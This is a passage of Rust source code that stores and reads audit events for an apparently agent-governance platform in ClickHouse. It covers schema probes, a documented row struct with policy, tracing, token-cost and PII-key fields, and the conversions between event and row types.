            return Ok(Vec::new());
        }
        let mut hits = Vec::new();
        for d in dropped_dims {
            // ── 1. Materialized column probe (if the dim had one). ──────
            if let Some(col) = d.column.as_deref() {
                // Sanitiser at the trust boundary — `col` is format!-interpolated
                // into SQL below. Reject anything that doesn't match the
                // `dim_*` allow-list rather than risk an injection. Fail-CLOSED.
                if validate_column_name(col).is_err() {
                    return Err(AgentumError::AuditQuery(format!(
                        "invalid dim column name in dropped set: {col}"
                    )));
                }
                let sql = format!(
                    "SELECT dateDiff('day', max(ts), now()) AS days_since \
                     FROM audit_events \
                     WHERE tenant_id = ? AND ts > now() - INTERVAL {days} DAY AND notEmpty({col}) \
                     HAVING max(ts) IS NOT NULL \
                     LIMIT 1",
                    days = window_days,
                    col = col,
                );
                let rows = self
                    .client
                    .query(&sql)
                    .bind(tenant_id.to_string())
                    .fetch_all::<i32>()
                    .await
                    .map_err(|e| {
                        AgentumError::AuditQuery(format!("clickhouse drop-dim probe: {e}"))
                    })?;
                if let Some(days_since) = rows.into_iter().next() {
                    hits.push((d.logical_name.clone(), days_since.max(0) as u32));
                    break;
                }
            }

            // ── 2. Overflow Map probe. ──────────────────────────────────
            // The logical name is bound as a query parameter — never
            // format-interpolated — so no sanitiser is required for it.
            // `mapContains(...)` alone is not enough because absent keys
            // resolve to `''` on read, the same as a row that explicitly
            // wrote an empty string; pair it with `notEmpty(...)` of the
            // value to mirror the materialized probe's semantics.
            let sql_overflow = format!(
                "SELECT dateDiff('day', max(ts), now()) AS days_since \
                 FROM audit_events \
                 WHERE tenant_id = ? \
                   AND ts > now() - INTERVAL {days} DAY \
                   AND mapContains(dim_overflow, ?) \
                   AND notEmpty(dim_overflow[?]) \
                 HAVING max(ts) IS NOT NULL \
                 LIMIT 1",
                days = window_days,
            );
            let rows = self
                .client
                .query(&sql_overflow)
                .bind(tenant_id.to_string())
                .bind(&d.logical_name)
                .bind(&d.logical_name)
                .fetch_all::<i32>()
                .await
                .map_err(|e| {
                    AgentumError::AuditQuery(format!("clickhouse drop-dim overflow probe: {e}"))
                })?;
            if let Some(days_since) = rows.into_iter().next() {
                hits.push((d.logical_name.clone(), days_since.max(0) as u32));
                break;
            }
        }
        Ok(hits)
    }

    /// **Deliberate break from the legacy `.ok()` swallow convention in
    /// `ensure_schema`.** The new ALTERs must propagate errors so
    /// that codec-conflict + invalid-column detection surface to the
    /// operator (and to the transactional install). Existing legacy
    /// `.ok()` column adds are left untouched.
    async fn exec_alter(&self, sql: &str) -> Result<(), AgentumError> {
        self.client
            .query(sql)
            .execute()
            .await
            .map_err(|e| AgentumError::Config(format!("clickhouse alter: {e}")))
    }

    /// Read `system.columns.type` to discover the type expression of an
    /// existing column. Returns `Ok(None)` if the column does not exist.
    ///
    /// **Naming note vs. the spec's "codec":** `ClickhouseHint::codec`
    /// in the schema is the column *type expression* (e.g.
    /// `LowCardinality(String)`), not the compression CODEC specifier.
    /// ClickHouse's `system.columns.compression_codec` field returns the
    /// CODEC specifier (often empty for default-compressed columns).
    /// The right column to probe is therefore `type` (renamed to
    /// `column_type` here to avoid the Rust keyword) — fall back to
    /// `data_type` if a future CH version drops `type` from `system.columns`.
    async fn column_type(&self, column: &str) -> Result<Option<String>, AgentumError> {
        // `type` is a reserved word in CH SQL — quote with backticks.
        let sql = "SELECT `type` FROM system.columns \
                   WHERE database = ? AND table = 'audit_events' AND name = ?";
        let opt: Option<String> = self
            .client
            .query(sql)
            .bind(&self.database)
            .bind(column)
            .fetch_optional::<String>()
            .await
            .map_err(|e| AgentumError::Config(format!("clickhouse system.columns probe: {e}")))?;
        Ok(opt.filter(|s| !s.is_empty()))
    }

    /// Probe `system.columns.default_kind` for `column` on `audit_events`.
    /// Returns one of `''`, `'DEFAULT'`, `'MATERIALIZED'`, `'ALIAS'`,
    /// or `Ok(None)` if the column does not exist. Used by the schema
    /// applier to skip the idempotent
    /// `MODIFY COLUMN` when the existing expression already matches.
    pub async fn column_default_kind(&self, column: &str) -> Result<Option<String>, AgentumError> {
        let sql = "SELECT default_kind FROM system.columns \
                   WHERE database = ? AND table = 'audit_events' AND name = ?";
        let opt: Option<String> = self
            .client
            .query(sql)
            .bind(&self.database)
            .bind(column)
            .fetch_optional::<String>()
            .await
            .map_err(|e| AgentumError::Config(format!("clickhouse default_kind probe: {e}")))?;
        Ok(opt)
    }

    /// R99 — validated `WHERE` predicates for an [`AuditRefinedFilter`]
    /// (via the pure [`ch_refined_conditions`]), with every `dim_<key>`
    /// column checked to exist. Returns the sorted dim pairs whose values the
    /// caller binds first, the predicates, and the free-text value bound
    /// after them. Shared by `count_refined` and `query_timeline_refined`.
    async fn refined_where<'a>(
        &self,
        f: &AuditRefinedFilter<'a>,
    ) -> Result<(Vec<(&'a String, &'a String)>, Vec<String>, Option<String>), AgentumError> {
        let mut dim_sorted: Vec<(&'a String, &'a String)> = Vec::new();
        if let Some(dim) = f.dim {
            // V01a — dim filter shape + cap guard. Mirrors `query`.
            validate_dim_filters(dim)?;
            dim_sorted = dim.iter().collect();
            dim_sorted.sort_by(|a, b| a.0.cmp(b.0));
        }
        let keys: Vec<&String> = dim_sorted.iter().map(|(k, _)| *k).collect();
        let (conditions, text) = ch_refined_conditions(f, &keys)?;
        for key in &keys {
            self.ensure_dim_column_exists(key).await?;
        }
        Ok((dim_sorted, conditions, text))
    }

    /// V01a — confirm a `dim_<key>` column exists on the
    /// `audit_events` table before the audit-query path interpolates it
    /// into a `WHERE dim_<key> = ?` predicate.
    ///
    /// Behaviour:
    ///   1. Positive cache hit ([`KNOWN_DIM_COLUMNS`]) → return `Ok(())`
    ///      without a round-trip. The cache is process-local and only
    ///      tracks columns that have been observed at least once.
    ///   2. Miss → issue a single `system.columns` probe; on present, add
    ///      to the cache and return `Ok(())`.
    ///   3. Absent → return
    ///      [`AgentumError::DimensionNotMaterialized`] so the handler maps
    ///      it to a 400 with `code: "dimension_not_materialized"` and the
    ///      operator knows to re-trigger `schema apply`.
    ///
    /// Caller MUST validate `dim_key` shape via [`validate_dim_key`]
    /// before calling — that guarantees `dim_<key>` is a safe column
    /// name to embed in the SQL.
    async fn ensure_dim_column_exists(&self, dim_key: &str) -> Result<(), AgentumError> {
        let column = format!("dim_{dim_key}");
        if KNOWN_DIM_COLUMNS.contains(&column) {
            return Ok(());
        }
        match self.column_type(&column).await? {
            Some(_) => {
                KNOWN_DIM_COLUMNS.insert(column);
                Ok(())
            }
            None => Err(AgentumError::DimensionNotMaterialized {
                dim_name: dim_key.to_string(),
            }),
        }
    }

    /// Create the hourly analytics materialized view if it does not exist.
    ///
    /// The MV pre-aggregates `audit_events` into hourly buckets so dashboard
    /// analytics queries scan O(hours) instead of O(raw_events).  At 10k events/s
    /// this is roughly a 36,000× reduction in data scanned for a 1-hour window.
    ///
    /// Uses `AggregatingMergeTree` (correct for partial aggregates) rather than
    /// `SummingMergeTree` (which only works for simple additive columns).
    ///
    /// DDL is idempotent — safe to call on every restart.
    pub async fn ensure_analytics_schema(&self) -> Result<(), AgentumError> {
        // Backing table for the materialized view.
        self.client
            .query(AUDIT_HOURLY_MV_TABLE_DDL)
            .execute()
            .await
            .ok(); // Ignore error — may exist already

        // U2 fix round 2 — the fill view now drops "Test a command" dry runs
        // (see [`audit_hourly_mv_fill_ddl`]). ClickHouse cannot change an
        // existing view's SELECT via `CREATE ... IF NOT EXISTS`, so the
        // filtered view is created under a new name and the unfiltered
        // legacy view is dropped right after. The backing table and its
        // data are untouched; rows already aggregated before the switch age
        // out with the table TTL. Idempotent on every restart.
        self.client
            .query(&audit_hourly_mv_fill_ddl())
            .execute()
            .await
            .ok(); // Idempotent — no error if view already exists
        self.client
            .query(&format!(
                "DROP VIEW IF EXISTS {AUDIT_HOURLY_MV_FILL_LEGACY}"
            ))
            .execute()
            .await
            .ok();

        Ok(())
    }

    /// Extracts `user` and `password` from a URL like `http://user:pass@host:port`,
    /// returning `(bare_url, Option<user>, Option<password>)`.
    fn parse_url_credentials(url: &str) -> (String, Option<String>, Option<String>) {
        // Try to find the authority part: after "://" and before the first "/"
        if let Some(after_scheme) = url.find("://").map(|i| i + 3) {
            let rest = &url[after_scheme..];
            // Find "@" which separates credentials from host
            if let Some(at_pos) = rest.find('@') {
                let credentials = &rest[..at_pos];
                let host_part = &rest[at_pos + 1..];
                let scheme = &url[..after_scheme]; // e.g. "http://"
                let bare_url = format!("{scheme}{host_part}");
                let (user, password) = if let Some(colon) = credentials.find(':') {
                    let u = credentials[..colon].to_string();
                    let p = credentials[colon + 1..].to_string();
                    (Some(u), Some(p))
                } else {
                    (Some(credentials.to_string()), None)
                };
                return (bare_url, user, password);
            }
        }
        (url.to_string(), None, None)
    }
}

/// Wire format for ClickHouse — kept separate from `AuditEvent` so schema changes
/// are isolated to this module.
///
/// Migration 076 added 12 new nullable columns. ClickHouse maps `Option<T>` to
/// `Nullable(T)` columns. String columns that carried empty-string-as-null in the
/// original schema keep that convention; the new columns use `Option<String>` so
/// NULL is preserved for pre-migration events.
#[derive(
    clickhouse::Row,
    serde::Serialize,
    serde::Deserialize,
    agentum_audit_macros::ClickHouseAuditRowColumns,
)]
struct ClickHouseAuditRow {
    event_id: String,
    event_type: String,
    /// Unix timestamp seconds (client-reported event time). ClickHouse
    /// `DateTime` (4-byte `UInt32`), encoded as raw `u32` in RowBinary. The
    /// 2106 cliff is a deferred maintenance migration (OPEN-38) — `ts` is an
    /// ORDER BY key + TTL-referenced and cannot be widened at runtime.
    ts: u32,
    /// Unix timestamp milliseconds (gateway ingest time). Stamped by
    /// FlightRecorder::enrich(). ClickHouse `Nullable(DateTime64(3, 'UTC'))`,
    /// encoded as raw `i64` ms in RowBinary — pre-076 rows carry NULL here.
    /// OPEN-38: widened from `Option<u32>` seconds (this column is neither an
    /// ORDER BY key nor TTL-referenced, so the runtime `MODIFY COLUMN` was
    /// accepted on the live table).
    log_timestamp: Option<i64>,
    tenant_id: String,
    /// Empty string when the actor and target share a tenant
    /// (dominant case; column DEFAULT ''). Populated only for cross-tenant
    /// SuperAdmin actions. Field name must match the CH column name —
    /// the `clickhouse::Row` derive uses serde field names as columns.
    target_tenant_id: String,
    /// Workspace that owns this event, resolved server-side via
    /// the `AgentResolver`. `Nullable(String)` in ClickHouse to
    /// match this table's `tenant_id String` convention; UUID values are
    /// stringified at the resolver boundary. `None` for tenant-wide
    /// events, un-onboarded agents, and historical rows.
    workspace_id: Option<String>,
    /// Project that owns this event, resolved alongside
    /// `workspace_id`. Same `Nullable(String)` shape and null-semantics.
    project_id: Option<String>,
    agent_id: String,
    session_id: String,
    actor: String,
    tool: String,
    resource: String,
    outcome: String,
    /// F-14 — the raw emitted outcome string, before canonicalization to the
    /// 7-value canonical vocabulary in `outcome`. Preserves the lossy
    /// sub-distinctions (`would_block` vs pure `observed`, `redacted` vs
    /// `filtered`, drift signals) for forensics and the amber observe tone in
    /// the audit stream UI. `LowCardinality(String) DEFAULT outcome` on the
    /// ClickHouse side (added by `ensure_schema`): legacy rows backfill to
    /// `outcome` so the column is never empty.
    outcome_raw: String,
    /// `None` maps to SQL NULL; matches the ClickHouse `Nullable(String)` column.
    rule_id: Option<String>,
    /// SHA-256 content hash (hex) of the Cedar PolicySet that produced the
    /// decision. Empty string for non-Cedar events. Audit accountability.
    policy_hash: String,
    /// Comma-separated list of `@advice("…")` annotation values from the
    /// matching policies. Empty for non-decision events. Stored as comma-
    /// joined to keep ClickHouse columnar: `Array(String)` works too but
    /// adds a code path; we'll evolve to Array if dashboards demand it.
    advice: String,
    /// Decision source label: `central_evaluated`, `central_cache_hit`,
    /// `local_pdp_evaluated`, `local_pdp_cache_hit`, or empty for non-
    /// decision events. Cache-effectiveness + PDP failover observability.
    decision_source: String,
    risk_score: f32,
    /// Categorical severity derived from event_type + risk_score.
    /// One of: CRITICAL, HIGH, MEDIUM, LOW, INFO. None for pre-076 rows.
    severity: Option<String>,
    /// Broad classification bucket. One of: security, compliance, operational, informational.
    classification: Option<String>,
    /// Direct caller IP at the ingest boundary (denormalized from http_context).
    source_ip: Option<String>,
    /// X-Request-ID / X-Correlation-ID from the ingest HTTP request.
    request_id: Option<String>,
    /// Full HTTP context JSON blob (method, path, status, latency, UA, geo).
    http_context: Option<String>,
    /// Resource state snapshot before mutation. JSON blob. None on read/create events.
    before_value: Option<String>,
    /// Resource state snapshot after mutation. JSON blob. None on delete/read events.
    after_value: Option<String>,
    /// Comma-separated list of changed field names. None when before_value is absent.
    changed_fields: Option<String>,
    /// Admin-plane operator email. PII — masked by the pipeline when applicable.
    operator_email: Option<String>,
    /// Admin-plane operator role at event time (e.g. "Admin", "Viewer").
    operator_role: Option<String>,
    /// JSON blob of tenant-defined key-value tags. Not PII-scanned.
    tags: Option<String>,
    /// JSON-serialised `serde_json::Value`.
    detail: String,
    user_id: String,
    user_email: String,
    user_trust: String,
    resource_id: String,
    /// W3C trace id (32 hex chars). Empty string when the request was untraced.
    trace_id: String,
    /// Per-tenant monotonic sequence number. None for older events.
    sequence_no: Option<u64>,
    /// Canonical user-registry id (mirror of `AuditEvent.agent_user_id`).
    /// `Nullable(String)` in ClickHouse to absorb historical rows. Stored as
    /// the UUID's hyphenated text form to match how `tenant_id` / `agent_id`
    /// are stored.
    agent_user_id: Option<String>,
    /// Resolved end-user tier (SUC-REWORK P3). Mirror of
    /// `AuditEvent.user_tier`. `LowCardinality(String) DEFAULT ''` on the
    /// ClickHouse side (added by `ensure_schema`); `None` collapses to `''`
    /// at the `From<&AuditEvent>` boundary. `"no-login"` for anonymous
    /// events, the agent-forwarded tier otherwise. Field name MUST match the
    /// CH column name — the `clickhouse::Row` derive uses serde field names
    /// as column names.
    user_tier: String,
    /// Canonical MCP server id the event's tool-call targeted (W14). Mirror of
    /// `AuditEvent.mcp_server_id`. `LowCardinality(String) DEFAULT ''` on the
    /// ClickHouse side (added by `ensure_schema`); `None` collapses to `''` at
    /// the `From<&AuditEvent>` boundary, symmetric with `user_tier`. Empty for
    /// non-MCP rows and MCP rows whose server_id could not be derived at
    /// ingest. Field name MUST match the CH column name — the
    /// `clickhouse::Row` derive uses serde field names as column names.
    mcp_server_id: String,
    /// Admin-plane operator stable id. Sibling of
    /// `operator_email`/`operator_role` (already persisted above); was
    /// previously silently dropped because the column did not exist on
    /// the row. `Nullable(String)` absorbs older rows.
    operator_id: Option<String>,
    /// W3C span id (16 hex chars) for the operation that
    /// emitted this event. Pairs with `trace_id` (already persisted) to
    /// reconstruct the per-span tree in the audit UI. `Nullable(String)`
    /// absorbs older and untraced rows.
    span_id: Option<String>,
    /// Parent span id for nested operations (W3C, 16 hex chars).
    /// Root spans carry NULL. Used by trace-tree rendering alongside
    /// `span_id`.
    parent_span_id: Option<String>,
    /// JSON-serialised `RiskDecomposition`. The struct contains
    /// a `Vec<RiskComponent>` where each component embeds an enum-tagged
    /// `RiskSource`, which the ClickHouse `Tuple(...)` shape cannot express;
    /// `Nullable(String)` JSON is the only viable encoding. Matches the
    /// `http_context` / `before_value` / `after_value` precedent on this
    /// same row.
    risk_decomposition: Option<String>,
    /// `Map(LowCardinality(String), String)` column populated
    /// from `AuditEvent.dimensions`. Serialized as `Vec<(String, String)>`
    /// because `clickhouse 0.11`'s RowBinary serializer has no `Map`
    /// support — `serialize_map` is `todo!()` and panics at runtime, while
    /// `serialize_seq` IS implemented and produces the LEB128-length-
    /// prefixed sequence of `(k, v)` tuples that the CH `Map(K, V)` column
    /// accepts on the wire. Empty when the event carries no dimensions.
    /// Keys are `dim.name` (matching `AuditEvent.dimensions` keys), values
    /// are the resolved string. `DimensionValue::Null` entries are dropped
    /// at projection time — CH Map keys cannot map to NULL, and we
    /// intentionally preserve the "absent vs present-but-empty" distinction
    /// by not encoding null as `""`. Field name MUST match the CH column
    /// name (`dim_overflow`) — the `clickhouse::Row` derive uses serde
    /// field names as column names.
    dim_overflow: Vec<(String, String)>,
    /// Agent revision live at decision time. `Nullable(UUID)`
    /// on the ClickHouse side; the `clickhouse::serde::uuid::option` adapter
    /// encodes `None` as SQL NULL and `Some(u)` as the 16-byte UUID payload.
    /// Populated by the apply step; older rows carry NULL.
    /// Field name MUST match the column name — the `clickhouse::Row` derive
    /// uses serde field names as column names.
    #[serde(with = "clickhouse::serde::uuid::option")]
    governing_revision_id: Option<uuid::Uuid>,
    /// SHA-256 of the manifest YAML for `governing_revision_id`.
    /// `Nullable(String)`; mirrors the encoding of the existing nullable
    /// string columns (`operator_id`, `span_id`, …) on this row.
    governing_revision_hash: Option<String>,
    /// When the external ACL resolver returned the membership
    /// set used in this decision. `Nullable(DateTime64(6))` on the
    /// ClickHouse side, encoded as `Option<i64>` microseconds since UNIX
    /// epoch on the wire (the `clickhouse 0.11` crate does not have a
    /// chrono feature, so `DateTime<Utc>` is converted at the
    /// `From<&AuditEvent>` boundary the same way `EndpointAuditRowWire`
    /// handles `occurred_at` / `received_at`).
    acl_resolver_resolved_at: Option<i64>,
    /// UUID of the HITL approval grant that short-circuited
    /// this decision. `Nullable(UUID)` on the ClickHouse side; the
    /// `clickhouse::serde::uuid::option` adapter encodes `None` as SQL NULL
    /// and `Some(u)` as the 16-byte UUID payload (same convention as
    /// `governing_revision_id` above). Populated only on the SDK
    /// `ApprovalGrantCache` short-circuit path — see
    /// `sdk/typescript/src/evaluation/cedar-client.ts`.
    #[serde(with = "clickhouse::serde::uuid::option")]
    hitl_grant_id: Option<uuid::Uuid>,
    /// `true` when this row records a cache-served
    /// decision (SDK in-process cache, approval-grant cache, or PDP/central
    /// cache) rather than a fresh evaluation. ClickHouse `Bool` (DEFAULT
    /// false on the ALTER); legacy rows persist as `false` and new
    /// emission sites flip it explicitly on the cache path.
    cache_hit: bool,
    /// eP1a — per-request governed-turn correlation id minted by the R22
    /// proxy. `Nullable(String)` on the ClickHouse side (legacy + non-R22 rows
    /// carry NULL); joins the turn's audit rows (`llm_call` /
    /// `llm_prompt_observed` / `llm_end`). Pure correlation primitive — no PII.
    /// Field name MUST match the column name (the `clickhouse::Row` derive uses
    /// serde field names as column names).
    turn_id: Option<String>,
    /// eP1b — wall-clock latency of the governed turn in milliseconds, set by
    /// the R22 proxy on the `llm_end` rows. `Nullable(Int64)` on the ClickHouse
    /// side, encoded as `Option<i64>` (the `clickhouse 0.11` crate has no
    /// unsigned-width adapter for nullable columns here; the `u64` is cast to
    /// `i64` at the `From<&AuditEvent>` boundary — same i64-on-the-wire
    /// convention as `acl_resolver_resolved_at` above). `None` (NULL) for every
    /// non-`llm_end` emit site and legacy rows. Field name MUST match the
    /// column name — the `clickhouse::Row` derive uses serde field names as
    /// column names.
    latency_ms: Option<i64>,
    /// eP1f — prompt (input) token count for the governed turn, parsed from the
    /// upstream non-streaming `usage` block by the R22 proxy. `Nullable(UInt64)`
    /// on the ClickHouse side, encoded directly as `Option<u64>` (token counts
    /// are naturally unsigned and within `u64`). `None` (NULL) for every
    /// non-carrier emit site, streaming turns (OQ-3 deferred), and legacy rows.
    /// Field name MUST match the column name — the `clickhouse::Row` derive uses
    /// serde field names as column names.
    prompt_tokens: Option<u64>,
    /// eP1f — completion (output) token count for the governed turn, parsed from
    /// the upstream non-streaming `usage` block by the R22 proxy. Same
    /// `Nullable(UInt64)` / `Option<u64>` shape + NULL rules as `prompt_tokens`.
    /// Field name MUST match the column name.
    completion_tokens: Option<u64>,
    /// eP1f — best-effort estimated USD cost of the governed turn (OQ-4, NOT
    /// billing-grade). `Nullable(Float64)` on the ClickHouse side, encoded as
    /// `Option<f64>` — f64 NOT f32: Float32 rounds money. `None` (NULL) when
    /// token counts are absent or the `(provider, model)` price is unknown, for
    /// non-carrier emit sites, and legacy rows. Field name MUST match the column
    /// name.
    cost_usd: Option<f64>,
    /// Fingerprint of the PII hash/tokenize secret active when this
    /// event's `detail.*` was masked. `Nullable(String) DEFAULT NULL` on the
    /// ClickHouse side; `None` for events with no PII operation, for events
    /// from non-SDK emit sites, and for rows emitted before Y06. Forensic
    /// queries that need to disambiguate which rotation epoch hashed a row
    /// filter on this column — `WHERE pii_key_id = '<fp>'` for a specific
    /// epoch, `WHERE pii_key_id IS NULL` for "predates Y06 or no PII".
    /// Field name MUST match the column name — the `clickhouse::Row`
    /// derive uses serde field names as column names.
    pii_key_id: Option<String>,
    /// Tenant tier at write time. `LowCardinality(String) DEFAULT ''` —
    /// drives the per-tier TTL expression added by TB1 (`ensure_schema`
    /// `MODIFY TTL`). `"unknown"` when the resolver misses; falls into the
    /// 365-day arm (intentional safe default). Mirrors
    /// `EndpointAuditRowWire.tenant_tier`.
    ///
    /// This field is write-path-only: it has NO counterpart on `AuditEvent`
    /// and is resolved server-side in `write_batch` via the
    /// `TenantTierResolver`. The `assert_audit_event_clickhouse_parity!`
    /// gate only asserts `AuditEvent → ClickHouseAuditRow` coverage (every
    /// persisted `AuditEvent` field has a row counterpart), never the
    /// reverse, so an extra row-only field is sound and needs no skip
    /// attribute. `From<&AuditEvent>` seeds this empty; `write_batch`
    /// overwrites it before insert.
    tenant_tier: String,
}

// Compile-time cross-struct parity gate. Asserts that every
// persisted field on `AuditEvent` (the canonical event shape in
// `agentum-core`) has a same-named field on `ClickHouseAuditRow`. The
// derive on each struct emits the const slice this macro consumes.
//
// A new persisted field on `AuditEvent` without a matching field on
// `ClickHouseAuditRow` (and without `#[audit_column(skip(...))]` on the
// `AuditEvent` side) makes the workspace fail to build with an
// assertion message. The expected next step on
// breakage is documented in the assertion text.
agentum_audit_macros::assert_audit_event_clickhouse_parity! {
    audit_event_fields = ::agentum_core::models::audit::AUDIT_EVENT_PERSISTED_FIELDS,
    clickhouse_row_fields = CLICKHOUSE_AUDIT_ROW_FIELDS,
}

impl From<&AuditEvent> for ClickHouseAuditRow {
    fn from(ev: &AuditEvent) -> Self {
        Self {
            event_id: ev.event_id.to_string(),
            event_type: ev.event_type.to_string(),
            ts: ev.ts.timestamp() as u32,
            log_timestamp: Some(ev.log_timestamp.timestamp_millis()),
            tenant_id: ev.tenant_id.clone(),
            // Collapse None → "" for the LowCardinality(String) column.
            target_tenant_id: ev.target_tenant_id.clone().unwrap_or_default(),
            // Pass through as-is; ClickHouse `Nullable(String)`
            // accepts `Option<String>` directly. None stays NULL on disk,
            // which is what we want for tenant-wide / un-onboarded rows.
            workspace_id: ev.workspace_id.clone(),
            project_id: ev.project_id.clone(),
            agent_id: ev.agent_id.clone(),
            session_id: ev.session_id.clone(),
            actor: ev.actor.clone(),
            tool: ev.tool.clone(),
            resource: ev.resource.clone(),
            // F-14 — defense-in-depth storage invariant: canonicalize even if a
            // future caller bypasses the flight-recorder chokepoint. Idempotent
            // (canonical → canonical is a no-op). `outcome_raw` preserves the
            // original: prefer the chokepoint-captured raw if set, else the raw
            // outcome on this event.
            outcome: crate::outcome::canonical_outcome(&ev.outcome).into_owned(),
            outcome_raw: ev.outcome_raw.clone().unwrap_or_else(|| ev.outcome.clone()),
            rule_id: ev.rule_id.clone(),
            policy_hash: ev.policy_hash.clone(),
            // Encode advice via the shared helper. Mirrors the
            // Postgres write_batch path; both go through the same
            // `encode_advice_column` so the storage shape is identical
            // and `decode_advice_column` round-trips both backends.
            advice: encode_advice_column(&ev.advice),
            decision_source: ev.decision_source.clone(),
            risk_score: ev.risk_score,
            severity: ev
                .severity
                .as_ref()
                .map(|s| format!("{s:?}").to_uppercase()),
            classification: ev
                .classification
                .as_ref()
                .map(|c| format!("{c:?}").to_lowercase()),
            source_ip: ev.source_ip.clone(),
            request_id: ev.request_id.clone(),
            http_context: ev
                .http_context
                .as_ref()
                .and_then(|c| serde_json::to_string(c).ok()),
            before_value: ev
                .before_value
                .as_ref()
                .and_then(|v| serde_json::to_string(v).ok()),
            after_value: ev
                .after_value
                .as_ref()
                .and_then(|v| serde_json::to_string(v).ok()),
            changed_fields: ev.changed_fields.as_ref().map(|f| f.join(",")),
            operator_email: ev.operator_email.clone(),
            operator_role: ev.operator_role.clone(),
            tags: ev.tags.as_ref().and_then(|t| serde_json::to_string(t).ok()),
            detail: ev.detail.to_string(),
            user_id: ev.user_id.clone().unwrap_or_default(),
            user_email: ev.user_email.clone().unwrap_or_default(),
            user_trust: ev.user_trust.clone().unwrap_or_default(),
            resource_id: ev.resource_id.clone().unwrap_or_default(),
            trace_id: ev.trace_id.clone().unwrap_or_default(),
            sequence_no: ev.sequence_no,
            agent_user_id: ev.agent_user_id.clone(),
            // Collapse None → "" for the LowCardinality(String) column.
            // `no-login` for anonymous, agent-forwarded tier otherwise.
            user_tier: ev.user_tier.clone().unwrap_or_default(),
            // W14: collapse None → "" for the LowCardinality(String) column.
            // Empty for non-MCP rows; the canonical server_id otherwise.
            mcp_server_id: ev.mcp_server_id.clone().unwrap_or_default(),
            // Previously these four AuditEvent fields existed on the
            // canonical struct but had no row counterpart, so they were
            // silently dropped on persist. Adding them here closes the drop.
            operator_id: ev.operator_id.clone(),
            span_id: ev.span_id.clone(),
            parent_span_id: ev.parent_span_id.clone(),
            // `RiskDecomposition` is JSON-serialised — see the field
            // comment on the row struct for the encoding rationale.
            risk_decomposition: ev
                .risk_decomposition
                .as_ref()
                .and_then(|d| serde_json::to_string(d).ok()),
            // Project `AuditEvent.dimensions` into the
            // `dim_overflow Map(LowCardinality(String), String)` column.
            // `BTreeMap` iterates in key order, so the resulting Vec is
            // deterministic per event (matters for snapshot tests + diff
            // stability). `DimensionValue::Null` is DROPPED, not encoded —
            // CH Map keys cannot map to NULL, and we intentionally do not
            // encode null as `""` to keep "absent" distinguishable from
            // "present-but-empty". All v1 dimensions land here; per-tenant
            // materialised `dim_<name>` columns stay empty for now.
            dim_overflow: ev
                .dimensions
                .iter()
                .filter_map(|(k, v)| match v {
                    agentum_core::models::audit::DimensionValue::String(s) => {
                        Some((k.clone(), s.clone()))
                    }
                    agentum_core::models::audit::DimensionValue::Null => None,
                })
                .collect(),
            // Governing-revision attribution. Pass UUID through
            // directly (the `clickhouse::serde::uuid::option` adapter on the
            // field handles None → NULL on the wire) and clone the hash.
            // `DateTime<Utc>` is converted to microseconds because the
            // `clickhouse 0.11` crate lacks a `chrono` feature and the
            // RowBinary encoding for `DateTime64(6, ?)` is a raw `i64`
            // micros — same convention as `EndpointAuditRowWire`.
            governing_revision_id: ev.governing_revision_id,
            governing_revision_hash: ev.governing_revision_hash.clone(),
            acl_resolver_resolved_at: ev.acl_resolver_resolved_at.map(|t| t.timestamp_micros()),
            // Pass HITL grant id and cache_hit through
            // unchanged. The UUID adapter on the field handles None → NULL on
            // the wire (same pattern as `governing_revision_id`); `cache_hit`
            // is a primitive `Bool` on the ClickHouse side.
            hitl_grant_id: ev.hitl_grant_id,
            cache_hit: ev.cache_hit,
            // eP1a: pass-through the R22 governed-turn correlation id. `None`
            // carries straight to NULL on the `Nullable(String)` column for
            // non-R22 emit sites and legacy rows.
            turn_id: ev.turn_id.clone(),
            // eP1b: cast the turn latency `u64` ms → `i64` for the
            // `Nullable(Int64)` column (the `clickhouse 0.11` crate encodes
            // nullable ints as `i64` on the wire — same convention as
            // `acl_resolver_resolved_at` above). Latency is bounded by request
            // timeouts, so the cast never overflows `i64`. `None` → NULL.
            latency_ms: ev.latency_ms.map(|ms| ms as i64),
            // eP1f: pass-through the upstream token counts + best-effort cost.
            // `Option<u64>`/`Option<f64>` map straight to the
            // `Nullable(UInt64)`/`Nullable(Float64)` columns; `None` → NULL for
            // non-carrier emit sites, streaming turns, and legacy rows.
            prompt_tokens: ev.prompt_tokens,
            completion_tokens: ev.completion_tokens,
            cost_usd: ev.cost_usd,
            // Y06: pass-through the masking-key fingerprint set by the
            // SDK PII pipeline (Y05). `None` carries straight to NULL on the
            // wire via the `Nullable(String)` column. The SDK is the only
            // populator; non-SDK emit sites leave this `None`.
            pii_key_id: ev.pii_key_id.clone(),
            // Stamped by `write_batch` via the `TenantTierResolver` before
            // insert. `From` has no async context, so seed empty here.
            tenant_tier: String::new(),
        }
    }
}

impl TryFrom<ClickHouseAuditRow> for AuditEvent {
    type Error = AgentumError;

    fn try_from(row: ClickHouseAuditRow) -> Result<Self, Self::Error> {
        use agentum_core::models::audit::AuditEventType;

        let event_id = uuid::Uuid::parse_str(&row.event_id)?;

        let event_type =
            AuditEventType::from_str(&row.event_type).map_err(AgentumError::AuditQuery)?;

        // `row.ts` is seconds since epoch (ClickHouse `DateTime`). The
        // millisecond widening (OPEN-38) is deferred — see the schema note in
        // `ensure_schema`.
        let ts = DateTime::<Utc>::from_timestamp(row.ts as i64, 0).unwrap_or_else(Utc::now);

        let detail: serde_json::Value = serde_json::from_str(&row.detail)
            .unwrap_or(serde_json::Value::Object(Default::default()));

        let rule_id = row.rule_id.filter(|s| !s.is_empty());

        let to_opt = |s: String| if s.is_empty() { None } else { Some(s) };

        // Split comma-joined advice back into Vec<String>.
        // Empty string → empty Vec (not a single-element vec containing "").
        let advice = if row.advice.is_empty() {
            Vec::new()
        } else {
            decode_advice_column(&row.advice)
        };

        Ok(AuditEvent {
            event_id,
            event_type,
            log_timestamp: ts,
            ts,
            tenant_id: row.tenant_id,
            // Collapse "" → None to preserve the "absent vs same-tenant"
            // distinction at the Rust boundary; symmetric with the encode in
            // `From<&AuditEvent>`.
            target_tenant_id: if row.target_tenant_id.is_empty() {
                None
            } else {
                Some(row.target_tenant_id)
            },
            // Preserve NULL semantics on the way back out. Empty
            // string here would be wrong (a real UUID is never empty), so
            // pass through directly.
            workspace_id: row.workspace_id,
            project_id: row.project_id,
            agent_id: row.agent_id,
            session_id: row.session_id,
            actor: row.actor,
            tool: row.tool,
            resource: row.resource,
            outcome: row.outcome,
            // F-14 — surface the preserved raw outcome on read so forensic /
            // UI consumers can recover the would_block/observed sub-distinction.
            // Empty string (a row written before the column existed and never
            // backfilled) collapses to None.
            outcome_raw: to_opt(row.outcome_raw),
